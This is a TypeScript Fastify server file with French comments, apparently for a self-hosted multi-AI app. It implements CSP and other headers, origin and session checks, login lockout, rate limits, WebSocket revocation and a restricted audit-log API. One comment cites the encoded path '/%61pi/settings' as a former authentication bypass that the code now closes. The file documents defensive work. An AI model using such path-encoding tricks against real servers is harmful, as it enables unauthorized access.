      sitePreview ? SITE_PREVIEW_CSP : staticPreview ? STATIC_PREVIEW_CSP : "default-src 'self'; script-src 'self' 'sha256-yByn3upImwbec4fUkXA7dRZiLYHrDisBxBCHq4kYG5A='; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; font-src 'self' data:; connect-src 'self' wss:; frame-ancestors 'none'; base-uri 'self'; form-action 'self'",
    );
    reply.header("Strict-Transport-Security", "max-age=31536000; includeSubDomains; preload");
    reply.header("X-Frame-Options", staticPreview ? "SAMEORIGIN" : "DENY");
    reply.header("X-Content-Type-Options", "nosniff");
    reply.header("Referrer-Policy", staticPreview ? "no-referrer" : "same-origin");
    // Spec 004 (dictée) : microphone autorisé pour la seule origine servie ; sans
    // `(self)`, Chrome refuse la reconnaissance vocale même si l'utilisateur
    // accepte (finding Codex P1). Tout le reste reste fermé.
    reply.header(
      "Permissions-Policy",
      "accelerometer=(), camera=(), geolocation=(), gyroscope=(), magnetometer=(), microphone=(self), payment=(), usb=()",
    );
    reply.header("Cross-Origin-Opener-Policy", "same-origin");
    reply.header("Cross-Origin-Resource-Policy", "same-origin");
    return payload;
  });

  // Contrôle d'origine + authentification sur toutes les requêtes REST.
  app.addHook("onRequest", async (req, reply) => {
    if (!originAllowed(req.headers.origin)) {
      await reply.code(403).send({ error: "Origin non autorisée" });
      return;
    }
    // Seules les routes /api/* sont gardées ; les statiques (UI) restent libres.
    //
    // Le routeur Fastify matche sur le chemin DÉCODÉ : garder sur `req.url` brut
    // laissait passer `/%61pi/settings` (bypass total de l'auth, du lockout et du
    // rate-limit, exploitable depuis les ingress publics). On décide donc sur le
    // chemin décodé, et on garde aussi la forme brute par ceinture+bretelles.
    const rawPath = req.url.split("?")[0];
    let path: string;
    try {
      path = decodeURIComponent(rawPath);
    } catch {
      // Séquence % malformée : aucun usage légitime, on refuse (fail-closed).
      await reply.code(400).send({ error: "Chemin invalide" });
      return;
    }
    if (rawPath.startsWith("/api/") || path.startsWith("/api/")) {
      // Écriture venue d'un autre site (le cookie SameSite=Strict part quand même vers
      // un autre PORT du même poste) : sans corps JSON ni en-tête propre à Boby, c'est
      // une requête « simple » du navigateur, sans préalable CORS : refusée. L'interface
      // de Boby est de la même origine (Sec-Fetch-Site same-origin) : non concernée.
      const site = req.headers["sec-fetch-site"];
      if (
        (site === "cross-site" || site === "same-site") &&
        !["GET", "HEAD", "OPTIONS"].includes(req.method) &&
        !String(req.headers["content-type"] ?? "").toLowerCase().startsWith("application/json") &&
        !req.headers["idempotency-key"]
      ) {
        await reply.code(415).send({ error: "Requête d'un autre site refusée : corps JSON attendu." });
        return;
      }
      const authed = isAuthed(req);
      // PR71.6 — bypass auth pour /api/eval/* UNIQUEMENT si BOBY_EVAL_MODE=1.
      // Brief 1 v0.89.4 / Codex P1 fix: le bypass /api/mcp/gateway/* est retiré.
      // Garder un flag eval oublié en prod = ouvrir la gateway MCP sans session.
      // Désormais BOBY_EVAL_MODE bypass uniquement /api/eval/* (réservé harness).
      const isEvalPath =
        process.env.BOBY_EVAL_MODE === "1" && path.startsWith("/api/eval/");
      const isOAuthCallbackPath = path.startsWith("/api/oauth/callback/");
      if (!PUBLIC_PATHS.has(path) && !isOAuthCallbackPath && !authed && !isEvalPath) {
        await reply.code(401).send({ error: "Non authentifié" });
        return;
      }
      // AH3 : lockout bruteforce sur /api/auth/login — bloque AVANT toute
      // tentative de verify (sinon un attaquant utilise le timing du verify
      // pour mesurer son progrès).
      if (path === "/api/auth/login" && loginFailures.isLocked(req.ip)) {
        const retryAfterMs = loginFailures.retryAfterMs(req.ip);
        await reply
          .header("Retry-After", String(Math.ceil(retryAfterMs / 1000)))
          .code(429)
          .send({ error: "Trop d'échecs récents, IP temporairement bloquée." });
        return;
      }
      // Rate-limit : strict sur /api/auth/login (anti brute-force), généreux sinon.
      const isLogin = path === "/api/auth/login";
      // Les lectures d'une session authentifiée ont leur propre seau (large) : naviguer
      // ne doit pas épuiser le quota des écritures ni faire répondre 429 à un écran.
      const authedRead = authed && !isLogin && (req.method === "GET" || req.method === "HEAD");
      const rkey = isLogin
        ? `login:${req.ip}`
        : authed
          ? `sid${authedRead ? "r" : ""}:${auditSid(req.cookies?.[SESSION_COOKIE] ?? "?")}`
          : `ip:${req.ip}`;
      const limit = isLogin ? RATE_MAX_LOGIN : authedRead ? RATE_MAX_READ : RATE_MAX_AUTHED;
      if (!checkRate(rkey, limit)) {
        insertAuditEvent("ratelimit.hit", "system", { key: rkey, path });
        await reply.code(429).send({ error: "Trop de requêtes" });
        return;
      }
    }
  });

  // --- Diffusion WebSocket -------------------------------------------------
  const clients = new Set<WebSocket>();
  // Registre de TOUTE socket authentifiée -> sa session. Distinct de `clients`,
  // qui ne sert qu'à `broadcast` et ne doit pas recevoir les sockets terminal.
  // /ws/terminal souffre du même défaut que /ws — session vérifiée au seul
  // upgrade — et doit donc être fermée par la même révocation.
  const authedSockets = new Map<WebSocket, string>();

  /** Enregistre une socket authentifiée et la retire d'elle-même à sa fermeture. */
  function trackAuthedSocket(ws: WebSocket, sid: string): void {
    authedSockets.set(ws, sid);
    ws.on("close", () => authedSockets.delete(ws));
  }

  /**
   * Ferme les WebSockets d'une session révoquée. `isAuthed` n'est évalué qu'à
   * l'upgrade : sans cette fermeture active, une socket ouverte survivait à la
   * révocation ET à la déconnexion, continuait de recevoir tout le flux de
   * `broadcast` (qui ne filtre par aucune session) et de traiter les commandes
   * entrantes, alors que le même cookie était refusé en HTTP (mesuré 2026-08-21).
   * Renvoie le nombre de sockets fermées.
   */
  function closeSocketsForSid(sid: string): number {
    let closed = 0;
    for (const [ws, owner] of authedSockets) {
      if (owner !== sid) continue;
      try {
        ws.close(1008, "session révoquée");
      } catch {
        /* socket déjà morte : purgée au close */
      }
      closed += 1;
    }
    return closed;
  }
  // Texte déjà diffusé des réponses en cours : la base ne le reçoit qu'à la fin, un
  // client qui recharge pendant la réponse le relit d'ici (sinon il n'en voit que la suite).
  const livePartials = new Map<string, string>();
  function broadcast(event: ServerEvent): void {
    if (event.type === "message.chunk" || event.type === "message.chunk.batch") {
      livePartials.set(event.messageId, (livePartials.get(event.messageId) ?? "") + event.delta);
      // Réponse jamais terminée (arrêt brutal) : on ne garde que les plus récentes.
      if (livePartials.size > 200) livePartials.delete(livePartials.keys().next().value as string);
    } else if (event.type === "message.done") livePartials.delete(event.messageId);
    noteBureauAction(event);
    const data = JSON.stringify(event);
    for (const ws of clients) {
      try {
        ws.send(data);
      } catch {
        /* socket fermé */
      }
    }
  }
  // Temps réel : les stores (runs, workflows, routines, approvals) diffusent leurs transitions.
  const offLive = addLiveEmit(broadcast);
  app.addHook("onClose", async () => { offLive(); });
  // Bureau v3 : actions en cours, relues à l'ouverture du Bureau et à chaque reconnexion.
  app.get("/api/bureau/actions", async () => ({ events: bureauActions(), tasks: bureauTasks() }));

  // Keepalive WebSocket.
  //
  // boby est exposé via un tunnel Cloudflare (myboby.org) et un Funnel
  // Tailscale : tous deux ferment une WebSocket restée SILENCIEUSE trop
  // longtemps. Un tour de débat enchaîne 7 agents en parallèle puis des
  // transitions de round — les trous sans le moindre octet dépassent ce délai.
  // La socket tombait donc en plein tour ; le client se reconnectait mais avait
  // déjà perdu les événements, d'où « le débat n'apparaît qu'après
  // rechargement » (audit ticket unique 2026-08-10, P0 #4).
  //
  // Un ping protocolaire suffit : il compte comme du trafic pour les deux
  // proxies sans polluer le flux applicatif. `unref()` pour ne pas retenir le
  // process (tests, arrêt propre).
  const wsPing = setInterval(() => {
    for (const ws of clients) {
      try { ws.ping(); } catch { /* socket déjà morte : purgée au close */ }
    }
  }, WS_PING_INTERVAL_MS);
  wsPing.unref();
  app.addHook("onClose", async () => { clearInterval(wsPing); });

  // Filet pour ce que la fermeture active ne couvre pas : expiration du TTL, et
  // rotation du jeton par la commande (scripts/rotate-token.ts), qui révoque en
  // base depuis un AUTRE processus et ne peut pas fermer les sockets d'ici.
  // Une lecture par socket toutes les 2 s (clé primaire) ; chaque trame reçue est
  // en plus contrôlée dans le handler, pour qu'une session révoquée n'exécute rien.
  // isAuthSessionActive et NON getAuthSession : ce dernier fait glisser
  // expires_at de 12 h à chaque appel, donc une socket ouverte prolongerait sa
  // session indéfiniment et ce filet annulerait l'expiration au lieu de la
  // faire respecter.
  const wsSessionCheck = setInterval(() => {
    for (const [ws, sid] of authedSockets) {
      if (isAuthSessionActive(sid)) continue;
      try { ws.close(1008, "session expirée"); } catch { /* déjà morte */ }
    }
  }, WS_SESSION_CHECK_MS);
  wsSessionCheck.unref();
  app.addHook("onClose", async () => { clearInterval(wsSessionCheck); });

  // Controllers d'annulation par conversation (mode discussion).
  const discussionControllers = new Map<string, AbortController>();

  /**
   * Un seul tour actif par conversation, Direct et Agentique compris. Renvoie la
   * promesse du tour, ou `null` si un tour est déjà en cours. Partagé entre la
   * WebSocket et la relance serveur d'une réponse à une question (spec 006).
   */
  function startServerTurn(cmd: SendCommand): Promise<void> | null {
    if (discussionControllers.has(cmd.conversationId)) return null;
    const ctrl = new AbortController();
    discussionControllers.set(cmd.conversationId, ctrl);
    return runTurn(cmd, broadcast, ctrl.signal).finally(() => {
      if (discussionControllers.get(cmd.conversationId) === ctrl) {
        discussionControllers.delete(cmd.conversationId);
        if (ctrl.signal.aborted) broadcast({ type: "discussion.stopped", conversationId: cmd.conversationId });
      }
    });
  }

  // Spec 006 — la réponse à une question est diffusée comme tout message, et
  // relance le tour (si `ask_human.auto_resume`) avec les IA déjà présentes
  // dans le fil ; la question part sur Telegram via le client courant.
  configureQuestionsRuntime({
    emit: broadcast,
    deliver: notifyQuestion,
    startTurn: (input: ResumeTurnInput) => {
      const conversation = getConversation(input.conversationId);
      if (!conversation) return null;
      const cmd = buildResumeCommand({
        conversation,
        messages: listMessages(input.conversationId),
        text: input.text,
        meta: input.meta,
        isKnownConnector: (id) => getConnector(id) !== undefined,
      });
      return cmd ? startServerTurn(cmd) : null;
    },
  });

  app.get("/ws", { websocket: true }, (socket: WebSocket, req: FastifyRequest) => {
    if (!originAllowed(req.headers.origin)) {
      socket.close(1008, "origin non autorisée");
      return;
    }
    if (!isAuthed(req)) {
      socket.close(1008, "non authentifié");
      return;
    }
    const sid = req.cookies?.[SESSION_COOKIE] ?? "?";
    // Deux valeurs distinctes, et les confondre est SILENCIEUX : le registre doit
    // garder le sid RÉEL (c'est à lui que closeSocketsForSid compare), la clé de
    // rate-limit et d'audit doit être l'empreinte. La fusion automatique de ces
    // deux correctifs produit l'inverse et ferme zéro socket.
    const wsSid = auditSid(sid);
    clients.add(socket);
    trackAuthedSocket(socket, sid);
    socket.on("message", async (raw: Buffer) => {
      // Session révoquée depuis un autre processus : aucune commande n'est exécutée.
      if (!isAuthSessionActive(sid)) {
        try { socket.close(1008, "session expirée"); } catch { /* déjà morte */ }
        return;
      }
      let payload: unknown;
      try {
        payload = JSON.parse(raw.toString());
      } catch {
        socket.send(JSON.stringify({ type: "error", message: "trame JSON invalide" }));
        return;
      }
      // Détection type de commande
      const type = (payload as Record<string, unknown>)?.type;
      if (type === "stop") {
        const cmd = parseStopCommand(payload);
        if (typeof cmd === "string") {
          socket.send(JSON.stringify({ type: "error", message: `Commande rejetée : ${cmd}` }));
          return;
        }
        const ctrl = discussionControllers.get(cmd.conversationId);
        if (ctrl) {
          ctrl.abort();
          // Keep ownership until runTurn and its child processes have settled.
        }
        return;
      }
      // Refus avant tout tour : la conversation visée est dite, pour que le client relie le refus à sa commande.
      const sentTo = (payload as Record<string, unknown>)?.conversationId;
      const requestId = (payload as Record<string, unknown>)?.clientRequestId;
      const refused = (message: string): void =>
        // `refused` : la demande n'a pas démarré ; l'interface rend le brouillon à son auteur.
        socket.send(JSON.stringify({ type: "error", message, refused: true, ...(typeof requestId === "string" ? { clientRequestId: requestId } : {}), ...(typeof sentTo === "string" ? { conversationId: sentTo } : {}) }));
      const cmd = parseSendCommand(payload);
      if (typeof cmd === "string") {
        refused(`Commande rejetée : ${cmd}`);
        return;
      }
      if (!checkRate(`ws:${wsSid}`, WS_RATE_MAX)) {
        insertAuditEvent("ratelimit.hit", "system", { key: `ws:${wsSid}`, path: "/ws" });
        refused("Trop de demandes d’affilée : patientez quelques secondes.");
        return;
      }
      if (cmd.clientRequestId) {
        const previous = findSentRequest(cmd.conversationId, cmd.clientRequestId);
        if (previous) {
          if (previous.content !== cmd.text) { refused("Cet identifiant désigne déjà une autre demande."); return; }
          socket.send(JSON.stringify({ type: "message.created", message: previous }));
          if (!discussionControllers.has(cmd.conversationId)) socket.send(JSON.stringify({ type: "turn.complete", conversationId: cmd.conversationId }));
          return;
        }
      }
      // One active turn per conversation, including Direct and Agentique.
      const turn = startServerTurn(cmd);
      if (!turn) {
        refused("Un tour est encore actif dans cette conversation.");
        return;
      }
      await turn;
    });
    socket.on("close", () => clients.delete(socket));
  });

  // --- Authentification --------------------------------------------------
  app.post("/api/auth/login", async (req, reply) => {
    const { token } = (req.body ?? {}) as { token?: string };
    const ip = req.ip ?? null;
    const ua = (req.headers["user-agent"] as string | undefined) ?? null;

    if (typeof token !== "string" || !verifyAuthToken(token)) {
      // AH3 : compte l'échec, lockout au seuil.
      const ipKey = ip ?? "unknown";
      const r = loginFailures.recordFailure(ipKey);
      insertAuditEvent("auth.login.failed", "anon", {
        ip,
        ua,
        failuresInWindow: r.failuresInWindow,
        locked: r.locked,
      });
      if (r.justLocked) {
        insertAuditEvent("auth.bruteforce.detected", "system", {
          ip,
          ua,
          failuresInWindow: r.failuresInWindow,
        });
      }
      return reply.code(401).send({ error: "Clé d'accès refusée" });
    }

    // AH2 : token expiré → on refuse le login, Bibi doit rotater.
    if (isAuthTokenExpired()) {
      const ageDays = getAuthTokenAgeDays();
      insertAuditEvent("auth.token.expired", "system", {
        ip,
        ua,
        ageDays,
        maxAgeDays: TOKEN_MAX_AGE_DAYS,
      });
      return reply.code(401).send({
        error: "token_expired",
        // Ne PAS proposer POST /api/auth/rotate ici : cette route exige une
        // session, or le login vient d'être refusé — c'était une impasse.
        // La rotation passe par un accès au serveur, et c'est voulu.
        message: `Token expiré (âge ${ageDays?.toFixed(1)}j > ${TOKEN_MAX_AGE_DAYS}j). Sur le serveur : \`npm run rotate-token\`.`,
      });
    }

    // AH3 : succès → reset compteur d'échecs pour cette IP.
    loginFailures.recordSuccess(ip ?? "unknown");
    // AH4 : on enregistre IP + user-agent dans la session.
    const session = createAuthSession(SESSION_TTL, { ip, userAgent: ua, interactive: true });
    reply.setCookie(SESSION_COOKIE, session.id, {
      ...sessionCookieBaseOpts(),
      maxAge: SESSION_TTL,
    });
    insertAuditEvent("auth.login", auditSid(session.id), { ip, ua });
    insertAuditEvent("auth.session.opened", auditSid(session.id), { ip, ua });
    return { ok: true };
  });

  app.post("/api/auth/logout", async (req, reply) => {
    const sid = req.cookies?.[SESSION_COOKIE];
    if (sid) {
      revokeAuthSession(sid);
      closeSocketsForSid(sid);
      insertAuditEvent("auth.logout", auditSid(sid), {});
      insertAuditEvent("auth.session.closed", auditSid(sid), { reason: "logout" });
    }
    // Attributs identiques au setCookie — sinon clear ignoré par le navigateur.
    reply.clearCookie(SESSION_COOKIE, sessionCookieBaseOpts());
    return { ok: true };
  });

  app.get("/api/auth/whoami", async (req) => {
    const sid = req.cookies?.[SESSION_COOKIE];
    const session = sid ? getAuthSession(sid, SESSION_TTL) : null;
    // Ne pas exposer le sessionId (audit Codex v0.2.0).
    // Expose tokenAgeDays pour permettre à l'UI de prévenir Bibi quand le
    // token approche de l'expiration (warning à 25j par ex.).
    const ageDays = getAuthTokenAgeDays();
    return session
      ? {
          authenticated: true,
          expiresAt: session.expires_at,
          tokenAgeDays: ageDays,
          tokenMaxAgeDays: TOKEN_MAX_AGE_DAYS,
        }
      : { authenticated: false };
  });

  // AH2 : rotation explicite du token maître. Demande authentification
  // (cookie session valide) — Bibi doit donc être loggué avant que le
  // token expire pour éviter le lock-out total. Renvoie le NOUVEAU token
  // une seule fois pour qu'elle le copie. Audit event séparé.
  app.post("/api/auth/rotate", async (req, reply) => {
    const sid = req.cookies?.[SESSION_COOKIE] ?? "?";
    const newToken = rotateAuthToken();
    // Les sessions ouvertes avec l'ancien jeton tombent avec lui. Celle qui
    // rotate est épargnée : l'app de bureau enregistre le nouveau jeton APRÈS
    // cet appel, la couper ici l'enfermerait dehors si l'enregistrement échoue.
    const revoked = revokeAllAuthSessions(sid);
    for (const id of revoked) closeSocketsForSid(id);
    insertAuditEvent("auth.token.rotated", auditSid(sid), {
      ip: req.ip ?? null,
      ua: req.headers["user-agent"] ?? null,
      sessionsRevoked: revoked.length,
    });
    return reply.code(200).send({
      ok: true,
      newToken,
      message:
        "Token rotated. Copy it now — it won't be shown again. Old token and all other sessions revoked.",
    });
  });

  // AH4 : liste les sessions actives (visibilité Bibi pour audit).
  // Ne renvoie pas le sid complet — seulement un préfixe pour identifier
  // sans permettre une attaque par devinette.
  app.get("/api/auth/sessions", async (req) => {
    const currentSid = req.cookies?.[SESSION_COOKIE] ?? null;
    const sessions = listActiveAuthSessions();
    return {
      sessions: sessions.map((s) => ({
        idPrefix: s.id.slice(0, 8),
        // Trait d'union entre ce panneau et le journal d'audit : celui-ci
        // n'expose plus que l'empreinte du sid. Sans cette clé, une ligne
        // d'audit suspecte ne serait plus rattachable à une session à révoquer.
        auditRef: auditSid(s.id),
        createdAt: s.created_at,
        lastSeenAt: s.last_seen_at,
        expiresAt: s.expires_at,
        ip: s.ip,
        userAgent: s.user_agent,
        isCurrent: s.id === currentSid,
      })),
    };
  });

  // AH4 : Bibi peut révoquer une session spécifique (panic button).
  app.post("/api/auth/sessions/revoke", async (req, reply) => {
    const { idPrefix } = (req.body ?? {}) as { idPrefix?: string };
    if (typeof idPrefix !== "string" || idPrefix.length < 8) {
      return reply.code(400).send({ error: "idPrefix (>=8 chars) requis" });
    }
    const sessions = listActiveAuthSessions();
    const target = sessions.find((s) => s.id.startsWith(idPrefix));
    if (!target) return reply.code(404).send({ error: "session introuvable" });
    revokeAuthSession(target.id);
    const revoker = req.cookies?.[SESSION_COOKIE];
    closeSocketsForSid(target.id);
    insertAuditEvent("auth.session.closed", auditSid(target.id), {
      reason: "manual_revoke",
      revokedBy: revoker ? auditSid(revoker) : null,
    });
    return { ok: true, revokedIdPrefix: target.id.slice(0, 8) };
  });

  // --- API REST ----------------------------------------------------------
  const BOOT_TS = Date.now();
  // Endpoint /api/version : permet de vérifier rapidement (curl ou UI) que
  // le navigateur tape bien le bon backend après un rebuild.
  const BUILD_HASH = String(Date.now());

  // Public minimal : ne fuit aucune info d'inventaire (audit Codex v0.2.0).
  //
  // `degraded` est le seul champ ajouté au contrat public : un booléen, sans
  // code ni détail. Il existe parce qu'un 200 `{"ok":true}` a masqué, le
  // 2026-08-20, un pipeline jobs qui bouclait à ~49 erreurs/seconde. Une gate
  // de déploiement DOIT exiger `ok === true && degraded === false` ; le code
  // HTTP seul ne prouve plus rien. `ok` reste la liveness (le process répond),
  // pour ne pas transformer une dégradation interne en panne vue de l'extérieur.
  app.get("/api/health", async function healthLiveness() {
    return { ok: true, degraded: isDegraded() };
  });
  // PR-CLEANUP v0.89.2 : /health racine pour monitoring externe
  // (uptime monitors, healthchecks.io, etc.). Différent de /api/health/*.
  // Pas sous /api/* donc pas soumis à l'auth hook.
  // BOBY-AUDIT-0011 : `/health` et `/api/version` annonçaient DEUX versions
  // différentes (`0.92.0` et `0.2.1-audit-fixes`), dont aucune ne référençait
  // le commit déployé. Une seule version fait foi, et elle porte la révision.
  // `revision: null` est assumé : mieux vaut l'absence de réponse qu'une
  // valeur inventée.
  app.get("/health", async () => ({
    ok: true,
    version: BOBY_VERSION,
    revision: buildRevision(),
    uptime_s: Math.floor(process.uptime()),
  }));
  app.get("/api/version", async () => ({
    version: BOBY_VERSION,
    revision: buildRevision(),
    build_id: BUILD_HASH,
    ts: new Date().toISOString(),
  }));

  // --- Push notifications (Web Push / VAPID) -----------------------------
  registerPushRoutes(app);

  // --- MCP runtime : web search + tools cross-IA -------------------------
  // Endpoints : GET /api/mcp/servers, GET /api/mcp/tools,
  // GET /api/mcp/policy, POST /api/mcp/call. Pipeline obligatoire
  // (check policy → sanitize → audit) défini dans mcp/security.ts.
  // NB : bootstrapMCPServers() est appelé séparément depuis index.ts (bootstrap process).
  registerMCPRoutes(app);

  // Détail des dégradations : authed (les codes et détails décrivent
  // l'intérieur du système). Source unique du diagnostic quand /api/health
  // renvoie degraded:true.
  app.get("/api/health/degradation", async function healthDegradation() {
    // `ts` vient du snapshot : c'est l'instant du CALCUL, pas celui de la
    // réponse. Un opérateur doit pouvoir dire de quand date le verdict.
    return { ok: true, ...degradationSnapshot() };
  });

  // Readiness détaillée : authed, et CLI checks cachés 30s pour éviter de
  // spawner `--version` à chaque hit.
  let readinessCache: { ts: number; configuration: string; data: unknown } | null = null;
  app.get("/api/health/readiness", async () => {
    const NOW = Date.now();
    // BOBY-AUDIT-0012 : la readiness doit refléter la configuration EFFECTIVE.
    // Elle sondait `gemini` alors que le connecteur utilise `agy`/GEMINI_CLI, et
    // testait `<cwd>/data/council.sqlite` en ignorant BOBY_DB_PATH — deux
    // signaux faux sur une instance isolée.
    //
    // Un connecteur sous KILL SWITCH n'est jamais sondé : `null` signifie
    // « non sondé, désactivé », ce qui n'est ni `true` ni `false`. C'est aussi
    // ce qui garantit qu'aucune commande AGY/Gemini n'est lancée tant que le
    // kill switch est posé.
    const cli: Record<string, boolean | null> = {};
    const binairesConnecteurs: { id: string; bin: string }[] = [
      { id: "claude", bin: process.env.CLAUDE_CLI || "claude" },
      { id: "codex", bin: process.env.CODEX_CLI || "codex" },
      { id: "gemini", bin: process.env.GEMINI_CLI || "agy" },
      { id: "kimi", bin: process.env.KIMI_CLI || "kimi" },
      { id: "opencode", bin: process.env.OPENCODE_CLI || "opencode" },
      { id: "grok_api", bin: process.env.GROK_CLI || "grok" },
    ];
    const configuration = JSON.stringify(binairesConnecteurs.map(({ id, bin }) => [id, bin, isKilled(id)]));
    if (readinessCache && readinessCache.configuration === configuration && NOW - readinessCache.ts < 30_000) {
      return readinessCache.data;
    }
    await Promise.all([
      ...binairesConnecteurs.map(async ({ id, bin }) => {
        if (isKilled(id)) {
          cli[id] = null;
          return;
        }
        cli[id] = await cliAvailable(bin);
      }),
      ...["docker", "ollama"].map(async (bin) => {
        cli[bin] = await cliAvailable(bin);
      }),
    ]);
    // Un killswitch peut changer pendant l'attente d'une autre sonde.
    for (const { id } of binairesConnecteurs) {
      if (isKilled(id)) cli[id] = null;
    }
    const data = {
      ok: true,
      ts: new Date().toISOString(),
      uptime_sec: Math.round((NOW - BOOT_TS) / 1000),
      db: existsSync(DB_PATH),
      db_path_source: process.env.BOBY_DB_PATH ? "BOBY_DB_PATH" : "defaut",
      cli,
      activeRuns: getActiveRunCount(),
    };
    readinessCache = { ts: NOW, configuration, data };
    return data;
  });

  // Health agents agrégé (authed) : lecture légère du préflight et du dernier
  // résultat d'inférence mémorisé. La vraie sonde, potentiellement payante, ne
  // part que sur POST /api/connectors/test à la demande explicite.
  let healthAgentsCache: { ts: number; data: unknown } | null = null;
  app.get("/api/health/agents", async () => {
    const NOW = Date.now();
    if (healthAgentsCache && NOW - healthAgentsCache.ts < 5_000) {
      return healthAgentsCache.data;
    }
    const measured = await Promise.all(
      listConnectors().filter((connector) => !connector.hideFromCouncil).map(async (connector) => {
        const started = Date.now();
        const info = await connectorInfo(connector, connector.tier < 2);
        return { info, latencyMs: Date.now() - started };
      }),
    );
    const agents = measured.map(({ info, latencyMs }) => ({
      id: info.id,
      displayName: info.displayName,
      tier: info.tier,
      kind: info.kind,
      enabled: info.enabled,
      ok: info.health?.ok === true,
      available: info.health?.available ?? false,
      authenticated: info.health?.authenticated ?? null,
      inference_tested: info.health?.inference_tested ?? false,
      failed: info.health?.failed ?? false,
      detail: info.health?.detail ?? "non testé",
      latencyMs,
    }));
    const data = {
      ok: agents.every((a) => !a.enabled || a.ok),
      ts: new Date().toISOString(),
      agents,
    };
    healthAgentsCache = { ts: NOW, data };
    return data;
  });

  // PR-HEALTH-MONITOR v0.89.3 — état du council vu par le monitor périodique.
  // Différent de /api/health/agents (préflight + dernière sonde en mémoire) :
  // ici on retourne le dernier état persisté en DB par le HealthMonitor.
  // Audit Codex P2 : cache 30s rendait breaker_state stale pendant le
  // cooldown initial (30s). Réduit à 2s pour que l'UI voie le cooldown
  // se décrémenter en quasi-temps réel.
  let healthConnectorsCache: { ts: number; data: unknown } | null = null;
  app.get("/api/health/connectors", async () => {
    const NOW = Date.now();
    if (healthConnectorsCache && NOW - healthConnectorsCache.ts < 2_000) {
      return healthConnectorsCache.data;
    }
    const { latestConnectorHealth } = await import("./db.ts");
    const { getRepairAttemptsFor } = await import("./health/monitor.ts");
    // PR-V099 Phase 2 — Expose circuit breaker state pour que l'UI voie le
    // cooldown actif (au lieu de prétendre via auto_repair:true comme avant).
    const { getBreakerState } = await import("./health/circuit_breaker.ts");
    const latest = latestConnectorHealth();
    const infos = await allConnectorInfo();
    const data = {
      ts: new Date().toISOString(),
      connectors: infos
        .filter((c) => !c.hideFromCouncil)
        .map((info) => {
          const row = latest.get(info.id);
          const breaker = getBreakerState(info.id);
          return {
            id: info.id,
            displayName: info.displayName,
            status: row?.status ?? "unknown",
            last_check: row?.checked_at ?? null,
            latency_ms: row?.latency_ms ?? null,
            last_error: row?.error ?? null,
            repair_attempts: getRepairAttemptsFor(info.id),
            // PR-V099 Phase 2 — Vraie info auto-repair : circuit breaker.
            breaker_state: breaker.state,
            breaker_consecutive_failures: breaker.consecutiveFailures,
            breaker_cooldown_remaining_ms: breaker.cooldownRemainingMs,
            breaker_last_error: breaker.lastError,
          };
        }),
    };
    healthConnectorsCache = { ts: NOW, data };
    return data;
  });

  // PR-V099 Phase 2 — Force repair (UI bouton "réinitialiser ce connecteur").
  // Reset le circuit breaker du connecteur → prochain appel = probe live.
  // Audit Codex P2 : ok doit refléter result.success (et non true par défaut).
  app.post<{ Params: { id: string } }>("/api/health/connectors/:id/repair", async (req, reply) => {
    const { repairConnector } = await import("./health/repair.ts");
    const result = await repairConnector(req.params.id);
    healthConnectorsCache = null; // bust cache pour rafraîchir l'UI direct
    return reply.send({ ok: result.success, ...result });
  });

  // Journal d'audit — projection publique uniquement.
  //
  // Avant : `{ events: listAuditEvents(200) }`, soit 200 `payload_json` BRUTS.
  // Mesuré sur la base de production le 2026-08-22 : 209 clés de payload
  // distinctes, dont `sessionId` (identifiant de session de terminal), `ip`,
  // `ua`, `username`, `chat_id`, `user_id`, `path`, `repo_root` ; et 692
  // événements dont la colonne `actor` contient un sid d'authentification en
  // clair, écrit avant le correctif de hachage et INEFFAÇABLE (table append-only,
  // triggers `no-update` et `no-delete`). L'authentification seule ne suffisait
  // pas : ces valeurs n'ont aucune raison de quitter le serveur.
  //
  // Trois verrous, tous côté serveur :
  //  1. `BOBY_AUDIT_API_ENABLED=1` requis. Boby n'a pas de rôles — il est
  //     mono-utilisateur, tout ce qui est authentifié EST Bibi — donc « accès
  //     administrateur explicite » se rend ici par un interrupteur explicite.
  //     Absent = fermé. Aucun appelant : `api.audit()` est déclaré dans
  //     src/web/lib/api.ts mais n'est appelé nulle part dans l'UI.
  //  2. Pagination stricte, plafond bas, curseur opaque : plus de « 200 d'un
  //     coup ».
  //  3. `projeterEvenementAudit` applique une liste FERMÉE de champs et
  //     pseudonymise l'acteur. Il n'existe aucun paramètre pour redemander le
  //     payload brut : ce serait rouvrir la porte qu'on ferme.
  app.get("/api/audit", async (req, reply) => {
    if (process.env.BOBY_AUDIT_API_ENABLED !== "1") {
      return reply.code(403).send({
        error:
          "Journal d'audit non exposé. Poser BOBY_AUDIT_API_ENABLED=1 (Doppler) pour l'ouvrir.",
      });
    }
    // Fastify fournit toujours un objet ; pas de `?? {}` dont l'opérande droit
    // serait mort et pèserait sur la couverture de diff.
    const q = req.query as { limit?: string; before?: unknown };
    let limit = AUDIT_LIMITE_DEFAUT;
    if (q.limit !== undefined) {
      const n = Number(q.limit);
      if (!Number.isInteger(n) || n < 1 || n > AUDIT_LIMITE_MAX) {
        return reply
          .code(400)
          .send({ error: `limit doit être un entier entre 1 et ${AUDIT_LIMITE_MAX}` });
      }
      limit = n;
    }
    if (q.before !== undefined && (typeof q.before !== "string" || q.before.length > 64)) {
      // `typeof !== "string"` couvre `?before=a&before=b`, que Fastify remonte en
      // tableau : sans ce test il partirait tel quel dans la requête SQL.
      return reply.code(400).send({ error: "before invalide" });
    }
    let page: ReturnType<typeof listAuditEventsPage>;
    try {
      page = listAuditEventsPage(limit, q.before as string | undefined);
    } catch {
      // Curseur inconnu : refus franc. Repartir silencieusement du début ferait
      // boucler un client paginant sur un journal qui a tourné.
      return reply.code(400).send({ error: "curseur `before` inconnu" });
    }
    return reply.send({
      events: page.events.map(projeterEvenementAudit),
      next_before: page.next_before,
    });
  });

  app.get("/api/connectors", async () => ({
    // PR-CLEANUP v0.89.2 — exclut hideFromCouncil (mock) du frontend UI.
    // Cohérent avec /api/council/pool. Pour la liste complète interne, utiliser
    // listConnectors() directement côté serveur.
    connectors: (await allConnectorInfo()).filter((c) => !c.hideFromCouncil),
  }));

  registerCodexConnectionRoutes(app);
  registerIaRoutes(app);

  app.post("/api/connectors/test", async () => ({
    connectors: (await probeAllConnectorInfo()).filter((c) => !c.hideFromCouncil),
  }));

  app.get("/api/council/pool", async () => {
    // PR-CLEANUP v0.89.2 : on filtre par hideFromCouncil au lieu de la whitelist
    // figée. Permet aux nouveaux connecteurs (ex GLM) d'apparaître automatiquement
    // dans le pool, et exclut mock + futurs internes.
    const infos = await allConnectorInfo();
    return {
      connectors: infos.filter((c) => !c.hideFromCouncil),
    };
  });

